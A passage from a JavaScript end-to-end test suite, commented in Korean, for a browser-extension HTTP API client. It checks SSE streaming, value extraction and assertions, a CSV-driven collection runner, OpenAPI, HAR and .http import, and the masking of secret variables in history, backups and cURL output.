  assert(new RegExp(`이벤트 ${r.n}개 · .* · 멈춤`).test(r.text), r.text.slice(0, 300));
  return `받는 중 ${r.live.rows}개 → 멈춘 뒤 응답에 ${r.n}개`;
});

await check('SSE: 타임아웃이 되면 끊고 그때까지 받은 이벤트를 응답으로 (오류 아님)', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const t = app.newRequestTab({ url: base + '/sse', settings: { timeout: 1000 } }, 'sse-timeout');
    await new Promise((r) => setTimeout(r, 200));
    const t0 = performance.now();
    const res = await app.send(t, { engine: 'browser' });
    return { ms: Math.round(performance.now() - t0), ok: res.ok, end: res.stream && res.stream.end, n: res.stream ? res.stream.events.length : -1, warnings: res.warnings || [] };
  }, BASE);
  assert(r.ok && r.end === 'timeout' && r.n >= 3 && r.ms < 3000, JSON.stringify(r));
  assert(r.warnings.some((w) => /타임아웃\(1000 ms\)이 되어 스트림을 끊었습니다/.test(w)), r.warnings.join(' / '));
  return `${r.ms} ms 에 끊음, 이벤트 ${r.n}개`;
});

await check('SSE: 서버가 끝낸 스트림은 Events 보기로 (이름·id·주석 수, JSON 이벤트는 눌러서 펼치면 큰 정수 그대로)', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const t = app.newRequestTab({ url: base + '/sse-done' }, 'sse-done');
    await new Promise((r) => setTimeout(r, 200));
    const res = await app.send(t, { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 100));
    const view = app.views.get(t.id).response;
    const rows = [...view.el.querySelectorAll('.sse-row')];
    rows[1] && rows[1].click();
    const pretty = (view.el.querySelector('.sse-json') || {}).textContent || '';
    return {
      ok: res.ok, end: res.stream && res.stream.end, events: res.stream ? res.stream.events.map((e) => [e.type, e.id, e.data]) : [], comments: res.stream && res.stream.comments,
      rows: rows.length, summary: (view.el.querySelector('.sse-summary') || {}).textContent || '', pretty,
    };
  }, BASE);
  assert(r.ok && r.end === 'closed' && r.rows === 3 && r.comments === 1, JSON.stringify(r).slice(0, 300));
  assert(JSON.stringify(r.events) === JSON.stringify([['message', '', 'first'], ['update', '42', '{"n":2,"big":1234567890123456789}'], ['message', '42', 'last']]), JSON.stringify(r.events));
  assert(/이벤트 3개/.test(r.summary) && /서버가 스트림을 끝냄/.test(r.summary) && /주석 1줄/.test(r.summary), r.summary);
  assert(/"big": 1234567890123456789/.test(r.pretty), r.pretty);
  return r.summary;
});

await check('Tests: 로그인 응답의 토큰·19자리 ID 를 변수로 꺼내 다음 요청에 쓰고, 확인 결과를 응답의 Tests 탭에 보여 줌', async () => {
  seen.length = 0;
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const env = app.createEnvironment('E2E-tests');
    app.setActiveEnv(env.id);
    const login = app.newRequestTab({
      method: 'POST', url: base + '/login',
      tests: {
        extract: [
          { name: 'token', from: 'json', path: '$.data.token', scope: 'env' },
          { name: 'orderId', from: 'json', path: '$.data.id', scope: 'env' },
          { name: 'reqId', from: 'header', path: 'x-request-id', scope: 'global' },
          { name: 'sess', from: 'cookie', path: 'SESSION', scope: 'collection' },
          { name: 'second', from: 'json', path: "$.items[?(@.name == 'lee')].name", scope: 'env' },
          { name: 'nothing', from: 'json', path: '$.nope', scope: 'env' },
        ],
        assert: [
          { target: 'status', op: 'eq', value: '200' },
          { target: 'json', path: '$.data.id', op: 'eq', value: '1234567890123456789' },
          { target: 'header', path: 'Content-Type', op: 'contains', value: 'json' },
          { target: 'time', op: 'lt', value: '60000' },
          { target: 'json', path: '$.data.token', op: 'eq', value: '{{token}}' },
          { target: 'json', path: '$.data.token', op: 'eq', value: 'wrong' },
        ],
      },
    }, 'login');
    await sleep(200);
    const res = await app.send(login, { engine: 'browser' });
    const view = app.views.get(login.id).response;
    const tab = [...view.el.querySelectorAll('.subtab')].find((b) => /Tests/.test(b.textContent));
    const badge = tab ? tab.querySelector('.count').className + ' ' + tab.textContent : '';
    tab && tab.click();
    await sleep(100);
    const text = view.el.innerText;
    const get = (vars, k) => (vars.find((v) => v.key === k) || {}).value;
    const envNow = app.store.state.environments.find((e) => e.id === env.id);
    // 히스토리 목록에도 확인 결과(통과/전체)
    document.querySelector('.rail-item[data-panel="history"]').click();
    await sleep(150);
    const histBadge = [...document.querySelectorAll('.hist-row')].find((x) => /\/login/.test(x.textContent))?.querySelector('.hist-checks');
    const histText = histBadge ? histBadge.className + ' ' + histBadge.textContent : '';
    document.querySelector('.rail-item[data-panel="collections"]').click();
    const me = app.newRequestTab({ url: base + '/me?id={{orderId}}', headers: [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }] }, 'me');
    await sleep(200);
    const r2 = await app.send(me, { engine: 'browser' });
    return {
      checks: { passed: res.checks.passed, failed: res.checks.failed, caps: res.checks.captures.map((c) => [c.name, c.ok, c.value ?? c.error, c.savedTo || '', c.note || '']) },
      // token 은 이름이 비밀 같아 비밀 변수로 저장된다 — 값은 행이 아니라 보관함에 있어 스코프로 읽는다
      env: {
        token: (app.getScope(me).get('token') || {}).value, tokenSecret: !!(envNow.variables.find((v) => v.key === 'token') || {}).secret,
        tokenRow: get(envNow.variables, 'token'), orderId: get(envNow.variables, 'orderId'), second: get(envNow.variables, 'second'),
      },
      globals: { reqId: get(app.store.state.globals.variables, 'reqId'), sess: get(app.store.state.globals.variables, 'sess') },
      badge, text, histText, history: app.store.state.history.find((h) => /\/login$/.test(h.request.url))?.checks,
      me: JSON.parse(new TextDecoder().decode(r2.body)),
    };
  }, BASE);
  assert(r.checks.passed === 5 && r.checks.failed === 1, JSON.stringify(r.checks));
  assert(JSON.stringify(r.checks.caps.map((c) => c.slice(0, 3))) === JSON.stringify([['token', true, 'tok-xyz'], ['orderId', true, '1234567890123456789'], ['reqId', true, 'r-7'], ['sess', true, 's-1'], ['second', true, 'lee'], ['nothing', false, '응답에서 값을 찾지 못했습니다']]), JSON.stringify(r.checks.caps));
  assert(r.checks.caps[0][3] === '환경 "E2E-tests"' && r.checks.caps[2][3] === '글로벌' && /컬렉션에 저장된 요청이 아니어서 글로벌/.test(r.checks.caps[3][4]), JSON.stringify(r.checks.caps));
  assert(r.env.token === 'tok-xyz' && r.env.tokenSecret && r.env.tokenRow === '' && r.env.orderId === '1234567890123456789' && r.env.second === 'lee' && r.globals.reqId === 'r-7' && r.globals.sess === 's-1', JSON.stringify({ env: r.env, globals: r.globals }));
  assert(/ck-bad/.test(r.badge) && /\(5\/6\)/.test(r.badge), r.badge);
  assert(/변수로 꺼낸 값 · 5\/6/.test(r.text) && /token = •+ \(비밀 변수\)/.test(r.text) && /확인 · 5\/6 통과/.test(r.text) && /찾은 값: "tok-xyz"/.test(r.text), r.text.slice(0, 400));
  assert(r.history && r.history.passed === 5 && r.history.failed === 1, JSON.stringify(r.history));
  assert(/ck-bad/.test(r.histText) && /5\/6/.test(r.histText), '히스토리 목록의 확인 결과: ' + r.histText);
  assert(r.me.auth === 'Bearer tok-xyz' && r.me.id === '1234567890123456789', JSON.stringify(r.me));
  const got = seen.find((s) => s.path.startsWith('/me'));
  assert(got && got.path === '/me?id=1234567890123456789', got && got.path);
  return `확인 ${r.checks.passed}/${r.checks.passed + r.checks.failed}, 다음 요청 Authorization=${r.me.auth}`;
});

await check('Tests 탭 화면: 줄 추가, 대상·비교에 따라 식·기대값 칸이 바뀜, 개수 표시, 응답을 못 받으면 실행 안 함', async () => {
  const r = await ev(page, async () => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const t = app.newRequestTab({ url: 'http://127.0.0.1:1/closed' }, 'tests-ui');
    await sleep(200);
    const view = app.views.get(t.id);
    const root = view.el;
    root.querySelector('.req-subtabs .subtab[data-sub="tests"]').click();
    await sleep(50);
    const buttons = () => [...root.querySelectorAll('.tests-pane .link-btn')];
    buttons().find((b) => /꺼내기 추가/.test(b.textContent)).click();
    await sleep(50);
    const nameIn = root.querySelector('.cap-table .kv-row:not(.kv-head) .kv-input');
    nameIn.value = 'code';
    nameIn.dispatchEvent(new Event('input', { bubbles: true }));
    const capSel = root.querySelector('.cap-table .kv-row:not(.kv-head) select');
    capSel.value = 'status';
    capSel.dispatchEvent(new Event('change', { bubbles: true }));
    const capExprNa = !!root.querySelector('.cap-table .kv-row:not(.kv-head) .kv-na');
    buttons().find((b) => /확인 추가/.test(b.textContent)).click();
    await sleep(50);
    buttons().find((b) => /확인 추가/.test(b.textContent)).click();
    await sleep(50);
    const rows = [...root.querySelectorAll('.ast-table .kv-row:not(.kv-head)')];
    const opSel = rows[1].querySelectorAll('select')[1];
    opSel.value = 'exists';
    opSel.dispatchEvent(new Event('change', { bubbles: true }));
    await sleep(50);
    const second = rows[1].querySelectorAll('.kv-na').length;
    const badge = root.querySelector('.req-subtabs .subtab[data-sub="tests"]').textContent;
    const res = await app.send(t, { engine: 'browser' });
    await sleep(200); // 변경 표시는 0.12초 모았다가 한 번에 한다
    return { tests: JSON.parse(JSON.stringify(t.draft.tests)), capExprNa, second, badge, skipped: res.checks && res.checks.skipped, dirty: t.dirty };
  });
  assert(r.tests.extract.length === 1 && r.tests.extract[0].name === 'code' && r.tests.extract[0].from === 'status' && r.capExprNa, JSON.stringify(r.tests.extract));
  assert(r.tests.assert.length === 2 && r.tests.assert[0].target === 'status' && r.tests.assert[0].value === '200' && r.tests.assert[1].target === 'json' && r.tests.assert[1].op === 'exists', JSON.stringify(r.tests.assert));
  assert(r.second === 1, '있음 비교인데 기대값 칸이 남음: ' + r.second);
  assert(/Tests\(3\)/.test(r.badge.replace(/\s/g, '')), r.badge);
  assert(/응답을 받지 못해 실행하지 않았습니다/.test(r.skipped || ''), String(r.skipped));
  assert(r.dirty, '고친 요청이 변경됨으로 표시되지 않음');
});

await check('러너: 데이터 파일(CSV) 행마다 컬렉션을 차례로 실행, 로그인 토큰·데이터 값이 다음 요청에 쓰이고 실패를 모음, 보고서·실패하면 멈춤', async () => {
  seen.length = 0;
  // 데이터 파일은 화면의 파일 선택 칸으로 넣는다 (CDP DOM.setFileInputFiles)
  const csvPath = path.join(PROFILE, 'runner-data.csv');
  fs.writeFileSync(csvPath, 'uid,memo\r\n1001,"첫, 번째"\r\n1234567890123456789,둘째\r\n');
  const setup = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const R = (id, name, method, url, tests, headers = []) => ({ id, type: 'request', name, request: { method, url, headers, tests } });
    app.store.state.collections.push({
      id: 'col_run', name: '러너 시험', description: '', auth: { type: 'none' }, variables: [{ id: 'cv1', key: 'base', value: base, enabled: true, description: '' }],
      items: [
        R('run_login', '로그인', 'POST', '{{base}}/login', { extract: [{ name: 'token', from: 'json', path: '$.data.token', scope: 'env' }], assert: [{ target: 'status', op: 'eq', value: '200' }] }),
        { id: 'run_fld', type: 'folder', name: '내 정보', items: [
          R('run_me', '조회', 'GET', '{{base}}/me?id={{uid}}', { extract: [], assert: [{ target: 'json', path: '$.auth', op: 'eq', value: 'Bearer {{token}}' }, { target: 'json', path: '$.id', op: 'eq', value: '{{uid}}' }] },
            [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }]),
          R('run_fail', '깨진 API', 'GET', '{{base}}/fail-me', { extract: [], assert: [{ target: 'status', op: 'eq', value: '200' }] }),
        ] },
      ],
    });
    app.store.changed('collections');
    const env = app.createEnvironment('러너 환경');
    app.setActiveEnv(env.id);
    const histBefore = app.store.state.history.length;
    app.openRunner('col_run');
    await sleep(300);
    return { histBefore, tabId: app.activeTab().id, type: app.activeTab().type };
  }, BASE);
  assert(setup.type === 'runner', '러너 탭이 열리지 않음: ' + setup.type);
  const { root } = await send('DOM.getDocument', { depth: -1 }, page.sessionId);
  const { nodeId } = await send('DOM.querySelector', { nodeId: root.nodeId, selector: '.runner-side input[type=file]' }, page.sessionId);
  await send('DOM.setFileInputFiles', { files: [csvPath], nodeId }, page.sessionId);
  const r = await ev(page, async (tabId, histBefore) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const view = app.views.get(tabId);
    for (let i = 0; i < 50 && !view.data; i++) await sleep(50);
    const dataText = view.el.querySelector('.runner-data') ? view.el.querySelector('.runner-data').innerText : '';
    view.el.querySelector('.runner-go').click();
    for (let i = 0; i < 200 && (view.running || !view.report); i++) await sleep(50);
    const m = await import('/js/runner.js');
    const rep = view.report;
    const junit = m.toJUnit(rep);
    const html = m.toHtml(rep);
    const out = {
      dataText,
      runs: rep.runs.map((x) => [x.iteration, x.item.id, x.status, x.failed, x.asserts.map((a) => (a.ok ? '1' : '0')).join('')]),
      summary: view.el.querySelector('.runner-summary').innerText,
      failRows: view.el.querySelectorAll('.runner-row.fail').length,
      groups: [...view.el.querySelectorAll('.runner-group-head')].map((g) => g.innerText),
      junitHead: junit.split('\n')[1],
      junitSuites: (junit.match(/<testsuite /g) || []).length,
      htmlHasSecret: html.includes('tok-xyz') || html.includes('1234567890123456789') || junit.includes('tok-xyz') || junit.includes('1234567890123456789'),
      junitTemplate: junit.includes('$.auth = Bearer {{token}}') && junit.includes('$.id = {{uid}}'),
      histAfter: app.store.state.history.length - histBefore,
    };
    // 실패하면 멈춤: 첫 반복의 셋째 요청에서 멈춤
    view.opts.stopOnFailure = true;
    view.build();
    view.el.querySelector('.runner-go').click();
    for (let i = 0; i < 200 && (view.running || !view.report || view.report === rep); i++) await sleep(50);
    out.stop = { runs: view.report.runs.length, stoppedOnFailure: view.report.stoppedOnFailure, text: view.el.querySelector('.runner-summary').innerText };
    return out;
  }, setup.tabId, setup.histBefore);
  const mePaths = seen.filter((s) => s.path.startsWith('/me')).map((s) => `${s.path} ${s.headers.authorization}`);
  assert(/runner-data\.csv/.test(r.dataText) && /행 2개/.test(r.dataText) && /\{\{uid\}\}/.test(r.dataText), r.dataText);
  assert(JSON.stringify(r.runs) === JSON.stringify([[0, 'run_login', 200, false, '1'], [0, 'run_me', 200, false, '11'], [0, 'run_fail', 500, true, '0'], [1, 'run_login', 200, false, '1'], [1, 'run_me', 200, false, '11'], [1, 'run_fail', 500, true, '0']]), JSON.stringify(r.runs));
  assert(mePaths[0] === '/me?id=1001 Bearer tok-xyz' && mePaths[1] === '/me?id=1234567890123456789 Bearer tok-xyz', JSON.stringify(mePaths));
  assert(/요청 6/.test(r.summary) && /실패 2/.test(r.summary) && /확인 6\/8 통과/.test(r.summary) && !/null|undefined/.test(r.summary) && r.failRows === 2, r.summary + ' / fail rows ' + r.failRows);
  assert(r.groups.length === 2 && /반복 1/.test(r.groups[0]) && /uid=1001/.test(r.groups[0]) && /memo=첫, 번째/.test(r.groups[0]), JSON.stringify(r.groups));
  // testcase: 반복마다 로그인(꺼내기 1·확인 1) + 조회(확인 2) + 깨진 API(확인 1) = 5, 두 번
  assert(/tests="10" failures="2" errors="0"/.test(r.junitHead) && r.junitSuites === 6, r.junitHead + ' suites=' + r.junitSuites);
  assert(!r.htmlHasSecret, '보고서에 토큰이나 데이터 값이 들어감');
  assert(r.junitTemplate, '보고서의 확인 설명에 변수를 바꾸기 전의 식이 없음');
  assert(r.histAfter === 0, '러너 실행이 히스토리에 남음: ' + r.histAfter);
  assert(r.stop.runs === 3 && r.stop.stoppedOnFailure && /실패해서 멈춤/.test(r.stop.text), JSON.stringify(r.stop));
  return `${r.summary.replace(/\s+/g, ' ')} · 실패하면 멈춤: ${r.stop.runs}개에서 멈춤`;
});

await check('가져오기: 주소에서 OpenAPI(YAML)를 받아 컬렉션으로, Path Variables 표에 값을 넣어 보내면 그 주소로 감 / HAR 붙여넣기', async () => {
  seen.length = 0;
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const before = app.store.state.collections.length;
    document.querySelector('.topbar button[title^="가져오기"]').click();
    await sleep(300);
    const urlIn = document.querySelector('.modal .import-url');
    urlIn.value = base + '/openapi.yaml';
    [...document.querySelectorAll('.modal button')].find((b) => b.textContent.trim() === '주소에서 가져오기').click();
    for (let i = 0; i < 60 && app.store.state.collections.length === before; i++) await sleep(100);
    const col = app.store.state.collections[app.store.state.collections.length - 1];
    const modalOpen = !!document.querySelector('.modal .import-url');
    const item = col.items[0];
    app.openItem(item.id);
    await sleep(300);
    const tab = app.activeTab();
    const view = app.views.get(tab.id);
    view.el.querySelector('.req-subtabs .subtab[data-sub="params"]').click();
    await sleep(100);
    const pvText = (view.el.querySelector('.pv-table') || {}).innerText || '';
    const valIn = view.el.querySelector('.pv-table .kv-row:not(.kv-head) .vi-input');
    const shown = valIn ? valIn.value : null;
    valIn.value = '99';
    valIn.dispatchEvent(new Event('input', { bubbles: true }));
    const res = await app.send(tab, { engine: 'browser' });
    // HAR: 붙여넣기 (정적 파일은 빼고 fetch 만)
    const har = JSON.stringify({ log: { entries: [
      { _resourceType: 'script', request: { method: 'GET', url: base + '/app.js', headers: [] } },
      { _resourceType: 'fetch', request: { method: 'POST', url: base + '/echo', headers: [{ name: 'content-type', value: 'application/json' }], postData: { mimeType: 'application/json', text: '{"from":"har"}' } } },
    ] } });
    const before2 = app.store.state.collections.length;
    if (!document.querySelector('.modal textarea.import-ta')) {
      document.querySelector('.topbar button[title^="가져오기"]').click();
      await sleep(300);
    }
    document.querySelector('.modal textarea.import-ta').value = har;
    [...document.querySelectorAll('.modal button')].find((b) => b.textContent.trim() === '가져오기').click();
    await sleep(300);
    const status = (document.querySelector('.modal .import-status') || {}).innerText || '';
    document.querySelectorAll('.modal-x').forEach((x) => x.click());
    const harCol = app.store.state.collections.length > before2 ? app.store.state.collections[app.store.state.collections.length - 1] : null;
    return {
      name: col.name, baseUrl: (col.variables.find((v) => v.key === 'baseUrl') || {}).value, url: item.request.url, modalOpen,
      pvText, shown, draftPv: JSON.parse(JSON.stringify(tab.draft.pathVars)), status: res.status, body: res.ok ? new TextDecoder().decode(res.body) : res.error.message,
      harCount: harCol ? harCol.items.length : -1, harBody: harCol ? harCol.items[0].request.body.raw : '', harStatus: status,
    };
  }, BASE);
  const hit = seen.find((s) => s.path.startsWith('/items/'));
  assert(r.name === 'E2E API' && r.baseUrl === BASE && r.url === '{{baseUrl}}/items/:itemId' && !r.modalOpen, JSON.stringify({ name: r.name, baseUrl: r.baseUrl, url: r.url, modalOpen: r.modalOpen }));
  assert(/:itemId/.test(r.pvText) && r.shown === '7', JSON.stringify({ pv: r.pvText, shown: r.shown }));
  assert(r.draftPv.length === 1 && r.draftPv[0].value === '99', JSON.stringify(r.draftPv));
  assert(hit && hit.path === '/items/99' && r.status === 200 && /"id":"99"/.test(r.body), JSON.stringify({ path: hit && hit.path, status: r.status, body: r.body }));
  assert(r.harCount === 1 && r.harBody === '{"from":"har"}' && /1개는 뺐습니다/.test(r.harStatus), JSON.stringify({ n: r.harCount, body: r.harBody, status: r.harStatus.slice(0, 200) }));
  return `OpenAPI → ${r.url} → 서버가 받은 주소 ${hit.path}`;
});

await check('가져오기: .http 파일 붙여넣기 → 컬렉션(파일 변수·요청 이름), 보내면 그 주소로 / 코드 보기의 .http 형식', async () => {
  seen.length = 0;
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
    const text = ['@base = ' + base, '', '### 에코 보내기', 'POST {{base}}/echo', 'Content-Type: application/json', 'X-From: http-file', '', '{"from":"http"}', ''].join('\n');
    const before = app.store.state.collections.length;
    document.querySelector('.topbar button[title^="가져오기"]').click();
    await sleep(300);
    document.querySelector('.modal textarea.import-ta').value = text;
    [...document.querySelectorAll('.modal button')].find((b) => b.textContent.trim() === '가져오기').click();
    await sleep(300);
    const status = (document.querySelector('.modal .import-status') || {}).innerText || '';
    document.querySelectorAll('.modal-x').forEach((x) => x.click());
    const col = app.store.state.collections.length > before ? app.store.state.collections[app.store.state.collections.length - 1] : null;
    if (!col) return { status, col: null };
    const item = col.items[0];
    app.openItem(item.id);
    await sleep(300);
    const tab = app.activeTab();
    const res = await app.send(tab, { engine: 'browser' });
    app.ui.toggleCodePanel(true);
    await sleep(200);
    const sel = document.querySelector('.cp-tools select');
    sel.value = 'http';
    sel.dispatchEvent(new Event('change', { bubbles: true }));
    let code = '';
    for (let i = 0; i < 30 && !/###/.test(code); i++) {
      await sleep(100);
      const tools = document.querySelector('.cp-tools');
      code = tools ? tools.parentElement.innerText : '';
    }
    const option = [...sel.options].find((o) => o.value === 'http');
    app.state.workspace.codeLang = 'curl';
    app.ui.toggleCodePanel(false);
    return {
      status, name: item.name, vars: col.variables.map((v) => `${v.key}=${v.value}`), url: item.request.url,
      sent: res.ok ? new TextDecoder().decode(res.body) : res.error.message, code, label: option ? option.textContent : '',
    };
  }, BASE);
  const hit = seen.find((x) => x.path === '/echo');
  assert(r.col !== null && r.name === '에코 보내기' && r.vars.join() === `base=${BASE}` && r.url === '{{base}}/echo', JSON.stringify(r).slice(0, 300));
  assert(hit && /"from":"http"/.test(r.sent), JSON.stringify({ hit: !!hit, sent: String(r.sent).slice(0, 200) }));
  assert(/\.http/.test(r.label) && r.code.includes(`POST ${BASE}/echo`) && r.code.includes('X-From: http-file') && r.code.includes('{"from":"http"}'), JSON.stringify({ label: r.label, code: r.code.slice(0, 300) }));
  return `${r.name} → ${hit.path}, 코드 보기 ${r.label}`;
});

await check('기본 타임아웃 60초: 예전 설정의 0(무제한)은 다시 열 때 한 번 60초로 바꾸고 알림', async () => {
  const fresh = await ev(page, () => ({ timeout: window.csApp.settings.timeout, rev: window.csApp.settings.settingsRev }));
  // 예전 판 설정(판 번호 없음, 0)을 넣고 이 탭이 덮어쓰지 않게 멈춘 뒤 다시 연다
  await ev(page, async () => {
    const s = { ...window.csApp.settings, timeout: 0 };
    delete s.settingsRev;
    window.csApp.store.suspended = true;
    await chrome.storage.local.set({ settings: s });
    setTimeout(() => location.reload(), 50);
  });
  await sleep(600);
  await waitApp(page);
  await sleep(300);
  const first = await ev(page, async () => ({
    timeout: window.csApp.settings.timeout,
    stored: (await chrome.storage.local.get('settings')).settings,
    toast: /기본 타임아웃을 60초로 바꿨습니다/.test(document.body.innerText),
  }));
  await ev(page, () => setTimeout(() => location.reload(), 50));
  await sleep(600);
  await waitApp(page);
  await sleep(300);
  const second = await ev(page, () => ({ timeout: window.csApp.settings.timeout, toast: /기본 타임아웃을 60초로 바꿨습니다/.test(document.body.innerText) }));
  assert(fresh.timeout === 60000 && fresh.rev === 2, JSON.stringify(fresh));
  assert(first.timeout === 60000 && first.stored.timeout === 60000 && first.stored.settingsRev === 2 && first.toast, JSON.stringify({ ...first, stored: { timeout: first.stored.timeout, rev: first.stored.settingsRev } }));
  assert(second.timeout === 60000 && !second.toast, JSON.stringify(second));
});

/* ---------------- 비밀 변수 ---------------- */
const SECRET = 'tok-SECRET-9b7c1e';
// 환경 "비밀시험" 에 token 을 만들고 환경 화면의 🔒 단추로 비밀로 표시한다
await check('비밀 변수: 🔒 로 표시하면 값은 보관함으로 옮겨지고(환경 저장값에는 없음) 가린 칸에 보임', async () => {
  const r = await ev(page, async (secret) => {
    const app = window.csApp;
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    const env = app.createEnvironment('비밀시험');
    env.variables.push({ id: 'kv_secret_test', key: 'token', value: secret, enabled: true, description: '' });
    app.setActiveEnv(env.id);
    app.openEnvironment(env.id);
    await new Promise((r) => setTimeout(r, 300));
    const tab = app.tabs.find((t) => t.type === 'environment' && t.refId === env.id);
    const el = app.views.get(tab.id).el;
    const row = [...el.querySelectorAll('.kv-row')].find((x) => [...x.querySelectorAll('input')].some((i) => i.value === 'token'));
    row.querySelector('.kv-lock').click();
    await new Promise((r) => setTimeout(r, 200));
    const row2 = [...el.querySelectorAll('.kv-row')].find((x) => [...x.querySelectorAll('input')].some((i) => i.value === 'token'));
    const inp = row2.querySelector('.kv-secret-input');
    app.store.changed('environments');
    await app.store.flush();
    await vault.flushNow();
    const st = await chrome.storage.local.get(['environments', 'vault']);
    return {
      secret: env.variables[0].secret === true, rowValue: env.variables[0].value, inType: inp && inp.type, inValue: inp && inp.value,
      envStored: JSON.stringify(st.environments).includes(secret), vaultStored: JSON.stringify(st.vault).includes(secret), envId: env.id,
    };
  }, SECRET);
  assert(r.secret && r.rowValue === '' && r.inType === 'password' && r.inValue === SECRET && !r.envStored && r.vaultStored, JSON.stringify(r));
});

await check('비밀 변수로 보낸 요청: 서버는 값을 받고, 히스토리·전체 백업·Postman 내보내기에는 값이 없음', async () => {
  seen.length = 0;
  const r = await ev(page, async (base, secret) => {
    const app = window.csApp;
    const tab = app.newRequestTab({ url: base + '/auth', headers: [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }] }, 'secret-send');
    await new Promise((r) => setTimeout(r, 200));
    const res = await app.send(tab, { engine: 'browser' });
    const env = app.activeEnv();
    const { exportPostmanEnvironment } = await import(chrome.runtime.getURL('js/postman.js'));
    const pm = exportPostmanEnvironment(env);
    return {
      status: res && res.status,
      history: JSON.stringify(app.state.history[0].request).includes(secret),
      historyRef: app.state.history[0].request.headers[0].value,
      backup: JSON.stringify(app.backupData()).includes(secret),
      backupRow: JSON.stringify(app.backupData().data.environments.find((e) => e.id === env.id).variables[0]),
      postman: pm.values.find((v) => v.key === 'token'),
    };
  }, BASE, SECRET);
  const got = seen.find((s) => s.path === '/auth');
  assert(r.status === 200 && got && got.headers.authorization === 'Bearer ' + SECRET, JSON.stringify({ r, got: got && got.headers.authorization }));
  assert(!r.history && r.historyRef === 'Bearer {{token}}' && !r.backup && /"secret":true/.test(r.backupRow), JSON.stringify(r));
  assert(r.postman && r.postman.value === '' && r.postman.type === 'secret', JSON.stringify(r.postman));
});

await check('코드 창·cURL 복사는 비밀 변수를 {{이름}} 으로, "비밀 값 넣기"를 켜면 값까지 · 자동완성도 가림', async () => {
  const r = await ev(page, async (base, secret) => {
    const app = window.csApp;
    const tab = app.newRequestTab({ url: base + '/auth', headers: [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }] }, 'secret-code');
    await new Promise((r) => setTimeout(r, 200));
    const masked = app.curlCommandFor(tab, await app.buildPrepared(tab, { engine: 'curl', mask: true }));
    const real = app.curlCommandFor(tab, await app.buildPrepared(tab, { engine: 'curl' }));
    const { MASK } = await import(chrome.runtime.getURL('js/secrets.js'));
    // {{ 자동완성 목록의 값 칸
    const url = app.views.get(tab.id).el.querySelector('.vi-input');
    url.focus();
    url.value = base + '/auth?x={{to';
    url.setSelectionRange(url.value.length, url.value.length);
    url.dispatchEvent(new Event('input', { bubbles: true }));
    await new Promise((r) => setTimeout(r, 150));
    const acVal = [...document.querySelectorAll('.var-ac-item')].map((x) => x.querySelector('.var-ac-val').textContent);
    url.blur();
    // cURL 탭의 명령 미리 보기와, 인증 탭이 만드는 자동 헤더 목록
    const t2 = app.newRequestTab({ url: base + '/auth', auth: { type: 'bearer', bearer: { token: '{{token}}' } } }, 'secret-auth-tab');
    await new Promise((r) => setTimeout(r, 200));
    const v2 = app.views.get(t2.id);
    v2.sub = 'curl';
    v2.renderPane();
    await new Promise((r) => setTimeout(r, 400));
    const preview = v2.curlPre ? v2.curlPre.textContent : '';
    const auto = (v2.computeAutoHeaders().find((x) => x.key === 'Authorization') || {}).value;
    return {
      masked: masked.includes('{{token}}') && !masked.includes(secret), real: real.includes(secret), acMasked: acVal.includes(MASK) && !acVal.some((v) => v.includes(secret)), acVal,
      preview: preview.includes('{{token}}') && !preview.includes(secret), auto,
    };
  }, BASE, SECRET);
  assert(r.masked && r.real && r.acMasked && r.preview && r.auto === 'Bearer {{token}}', JSON.stringify(r));
});

await check('히스토리: 직접 쓴 Authorization 값은 남기지 않고, 다시 열면 알림', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const tab = app.newRequestTab({ url: base + '/auth', headers: [{ key: 'Authorization', value: 'Bearer literal-ABCDEF-123', enabled: true }] }, 'literal');
    await new Promise((r) => setTimeout(r, 200));
    await app.send(tab, { engine: 'browser' });
    const e = app.state.history[0];
    app.openHistory(e);
    await new Promise((r) => setTimeout(r, 200));
    return { value: e.request.headers[0].value, redacted: e.redacted, toast: /히스토리에는 Authorization 머리글을\(를\) 남기지 않았습니다/.test(document.body.innerText) };
  }, BASE);
  assert(r.value === '' && JSON.stringify(r.redacted) === '["Authorization 머리글"]' && r.toast, JSON.stringify(r));
});

await check('Tests 탭에서 꺼낸 accessToken 은 처음부터 비밀 변수로 저장 (응답 화면에서도 가림)', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    const tab = app.newRequestTab({
      method: 'POST', url: base + '/echo', body: { mode: 'raw', rawLanguage: 'json', raw: '{"accessToken":"from-response-777"}' },
      tests: { extract: [{ name: 'accessToken', from: 'json', path: '$.accessToken', enabled: true, scope: 'env' }], assert: [] },
    }, 'extract-secret');
    await new Promise((r) => setTimeout(r, 200));
    await app.send(tab, { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 300));
    const env = app.activeEnv();
    const row = env.variables.find((v) => v.key === 'accessToken');
    const view = app.views.get(tab.id);
    view.response.sub = 'tests';
    view.response.render();
    await new Promise((r) => setTimeout(r, 200));
    const testsText = view.response.el.innerText;
    return { secret: !!(row && row.secret), rowValue: row && row.value, vault: row && vault.get(row.id), shown: testsText.includes('from-response-777'), masked: /accessToken = •+ \(비밀 변수\)/.test(testsText) };
  }, BASE);
  assert(r.secret && r.rowValue === '' && r.vault === 'from-response-777' && !r.shown && r.masked, JSON.stringify(r));
});

await check('비밀번호로 암호화: 저장소에 평문이 없고, 앱을 다시 열어도 같은 브라우저 세션이면 묻지 않음', async () => {
  const r1 = await ev(page, async (secret) => {
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
